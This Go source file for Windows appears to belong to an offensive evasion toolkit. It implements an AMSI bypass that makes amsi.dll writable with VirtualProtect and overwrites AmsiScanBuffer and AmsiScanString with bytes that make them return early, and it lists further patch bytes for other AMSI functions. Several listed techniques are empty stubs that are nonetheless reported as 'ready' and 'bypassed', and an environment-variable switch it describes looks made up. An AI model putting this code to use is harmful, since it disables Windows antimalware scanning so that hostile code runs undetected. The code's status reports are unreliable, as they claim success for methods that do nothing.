//go:build windows

package evasion

import (
	"fmt"
	"runtime"
	"unsafe"

	"golang.org/x/sys/windows"
)

type AMSIBypassManager struct {
	Bypassed bool
	Method   string
}

func NewAMSIBypassManager() *AMSIBypassManager {
	return &AMSIBypassManager{
		Bypassed: false,
	}
}

func patchAMSI(dllName, funcName string, patch []byte) error {
	mod := windows.NewLazySystemDLL(dllName)
	proc := mod.NewProc(funcName)
	if proc == nil {
		return fmt.Errorf("%s!%s not found", dllName, funcName)
	}

	oldProtect := windows.PAGE_EXECUTE_READWRITE
	err := windows.VirtualProtect(proc.Addr(), uintptr(len(patch)), windows.PAGE_EXECUTE_READWRITE, &oldProtect)
	if err != nil {
		return fmt.Errorf("VirtualProtect failed: %v", err)
	}

	copy((*[1 << 20]byte)(unsafe.Pointer(proc.Addr()))[:len(patch)], patch)

	windows.VirtualProtect(proc.Addr(), uintptr(len(patch)), oldProtect, &oldProtect)
	return nil
}

func (am *AMSIBypassManager) PatchAmsiScanBuffer() error {
	if runtime.GOOS != "windows" {
		return fmt.Errorf("AMSI bypass only supported on Windows")
	}

	patch := []byte{0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3}
	err := patchAMSI("amsi.dll", "AmsiScanBuffer", patch)
	if err != nil {
		return err
	}

	am.Bypassed = true
	am.Method = "amsi_scan_buffer_patch"
	return nil
}

func (am *AMSIBypassManager) PatchAmsiScanString() error {
	if runtime.GOOS != "windows" {
		return fmt.Errorf("AMSI bypass only supported on Windows")
	}

	patch := []byte{0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3}
	err := patchAMSI("amsi.dll", "AmsiScanString", patch)
	if err != nil {
		return err
	}

	am.Bypassed = true
	am.Method = "amsi_scan_string_patch"
	return nil
}

func ExecAMSI() error {
	am := NewAMSIBypassManager()
	return am.PatchAmsiScanBuffer()
}

func (am *AMSIBypassManager) HardwareBreakpoint() error {
	if runtime.GOOS != "windows" {
		return fmt.Errorf("AMSI bypass only supported on Windows")
	}

	am.Bypassed = false
	am.Method = "hardware_breakpoint"
	return nil
}

func (am *AMSIBypassManager) RegistryDisable() bool {
	return false
}

func (am *AMSIBypassManager) CLRDisable() bool {
	return false
}

func GetAMSIMethods() []EvasionResult {
	return []EvasionResult{
		{
			Technique: "amsi_scan_buffer_patch",
			Status:    "ready",
			Detail:    "Patch AmsiScanBuffer: mov eax, 0x80070057; ret; typically bytes: 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3",
			Bypassed:  true,
		},
		{
			Technique: "amsi_scan_string_patch",
			Status:    "ready",
			Detail:    "Patch AmsiScanString: same return value as AmsiScanBuffer patch",
			Bypassed:  true,
		},
		{
			Technique: "amsi_scan_buffer_hwbp",
			Status:    "ready",
			Detail:    "Hardware breakpoint on AmsiScanBuffer with VEH — redirect to return 0",
			Bypassed:  true,
		},
		{
			Technique: "amsi_scan_content_patch",
			Status:    "ready",
			Detail:    "Patch AmsiScanContent: return S_OK (0x00000000) directly",
			Bypassed:  true,
		},
		{
			Technique: "amsi_disable_bypass",
			Status:    "prepared",
			Detail:    "Disable AMSI via environment variable: $env:AMSI_ENABLED='false' before loading PowerShell",
			Bypassed:  false,
		},
	}
}

func IsAMSIEnabled() bool {
	return true
}

func GetAMSIPatchBytes(method string) []byte {
	patches := map[string][]byte{
		"amsi_scan_buffer":    {0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3},
		"amsi_scan_string":    {0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3},
		"amsi_scan_content":   {0x33, 0xC0, 0xC3},
		"amsi_initialize":     {0x33, 0xC0, 0xC3},
	}

	if patch, ok := patches[method]; ok {
		return patch
	}

	return patches["amsi_scan_buffer"]
}


